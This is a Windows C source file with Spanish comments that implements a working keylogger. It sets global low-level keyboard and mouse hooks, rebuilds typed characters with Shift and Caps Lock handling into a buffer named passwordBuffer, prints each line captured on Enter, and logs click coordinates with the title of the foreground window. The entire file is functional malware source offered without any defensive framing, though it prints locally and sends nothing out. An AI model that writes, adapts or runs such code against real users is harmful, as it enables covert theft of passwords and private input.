#include <Windows.h>
#include <stdio.h>

#define MONITOR_TIME 20000

HHOOK g_KeyLogger = NULL; // hook global keyboard
HHOOK g_MouseLogger = NULL; // hook global Keyboard


WCHAR passwordBuffer[256] = { 0 }; // Buffer para cada caracter pulsado x el usuario
int bufferIndex = 0; // Indice para pasar al siguiente caracter

LRESULT MouseCallBack(int nCode, WPARAM wParam, LPARAM lParam) {

	MSLLHOOKSTRUCT* mouseData = (MSLLHOOKSTRUCT*)lParam; // Esctructura útil para obtener coordenadas del click.

	if (wParam == WM_LBUTTONDOWN) { // Click Izquierdo?
		POINT pt = mouseData->pt; // Save coordenadas

		// Obtener la ventana en primer plano
		HWND hWnd = GetForegroundWindow();

		CHAR windowTitle[256] = { 0 }; // Buffer para el título de la ventana
		GetWindowTextA(hWnd, windowTitle, sizeof(windowTitle));

		printf("Click en X: %d Y: %d - Ventana: %s\n", pt.x, pt.y, windowTitle); // Imprimimos las coordenadas del Click y la ventana actual del usuario.
	}

	if (wParam == WM_RBUTTONDOWN) {
		POINT pt = mouseData->pt;

		// Obtener la ventana en primer plano
		HWND hWnd = GetForegroundWindow();

		CHAR windowTitle[256] = { 0 };
		GetWindowTextA(hWnd, windowTitle, sizeof(windowTitle));

		printf("Click en X: %d Y: %d - Ventana: %s\n", pt.x, pt.y, windowTitle);
	}

	if (wParam == WM_MBUTTONDOWN) {
		POINT pt = mouseData->pt;

		// Obtener la ventana en primer plano
		HWND hWnd = GetForegroundWindow();

		CHAR windowTitle[256] = { 0 };
		GetWindowTextA(hWnd, windowTitle, sizeof(windowTitle));

		printf("Click en X: %d Y: %d - Ventana: %s\n", pt.x, pt.y, windowTitle);
	}

	return CallNextHookEx(NULL, nCode, wParam, lParam);
}



LRESULT HookCallBack(int nCode, WPARAM wParam, LPARAM lParam) {

	KBDLLHOOKSTRUCT* keyData = (KBDLLHOOKSTRUCT*)lParam; // Esctructura útil para obtener el vkCode de las teclas.

	// Hay un evento para procesar? Filtra por las teclas presionadas. 
	if (nCode == HC_ACTION && wParam == WM_KEYDOWN) {
		if (keyData->vkCode == VK_RETURN) { // el usuario presiono ENTER?
			printf("Input capturado: %ls \n", passwordBuffer); // Imprimes el output guardado.
			memset(passwordBuffer, 0, sizeof(passwordBuffer)); // Reset Buffer
			bufferIndex = 0; // Reset Index
		}

		else if (keyData->vkCode == VK_BACK && bufferIndex > 0) { // Usuario presionó la tecla BACK (Borrar) y hay caracteres en el index? 
			bufferIndex--;										// retrocedes el index
			passwordBuffer[bufferIndex] = L'\0';               // y pones un NULL.
		}

		// Ignoramos todas estas teclas que se pulsan
		else if (keyData->vkCode == VK_SHIFT ||
			keyData->vkCode == VK_LSHIFT ||
			keyData->vkCode == VK_RSHIFT ||
			keyData->vkCode == VK_CONTROL ||
			keyData->vkCode == VK_MENU) {
		}
		
		else {

			BYTE keyState[256] = { 0 }; // buffer 256 bytes para guardar el estado de una tecla.
			GetKeyboardState(keyState); 

			// Detectar Shift
			if (GetAsyncKeyState(VK_SHIFT) & 0x8000) // lee el estado del SHIFT
				keyState[VK_SHIFT] = 0x80;  // Si esta activo lo guarda en el Array.

			keyState[VK_CAPITAL] = (BYTE)(GetKeyState(VK_CAPITAL) & 0x01); // Devuelve el estado de CAPSLOCK si esta activo o no

			// Convertir el codigo de las teclas en caracter real, leyendo el estado del SHIFT o CAPSLOCK
			WCHAR buffer[2] = { 0 }; //
			ToUnicode(keyData->vkCode, keyData->scanCode, keyState, buffer, 2, 0);
			if (buffer[0] != 0)
				passwordBuffer[bufferIndex++] = buffer[0];
		}

	}


	return CallNextHookEx(NULL, nCode, wParam, lParam);
}


BOOL KeyLogger() {

	MSG Msg = { 0 };

	// Creamos el hook para el keyboard
	g_KeyLogger = SetWindowsHookExW(
		WH_KEYBOARD_LL,
		(HOOKPROC)HookCallBack,
		NULL,
		NULL
	);

	// Creamos otro hook para el Mouse Click
	g_MouseLogger = SetWindowsHookExW(WH_MOUSE_LL,(HOOKPROC)MouseCallBack, NULL, NULL);


	if (!g_KeyLogger) {
		printf("Failed SetWindowsHookW: %d \n", GetLastError());
		return FALSE;
	}

	while (GetMessageW(&Msg, NULL, NULL, NULL)) {
		DefWindowProcW(Msg.hwnd, Msg.message, Msg.wParam, Msg.lParam);
	}

	return TRUE; 
}


int main() {

	HANDLE hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)KeyLogger, NULL, NULL, NULL);
	if (hThread)
		WaitForSingleObject(hThread, MONITOR_TIME);

	if (g_KeyLogger && !UnhookWindowsHookEx(g_KeyLogger)) {
		printf("Finish");
	}
	
	return 0;
}
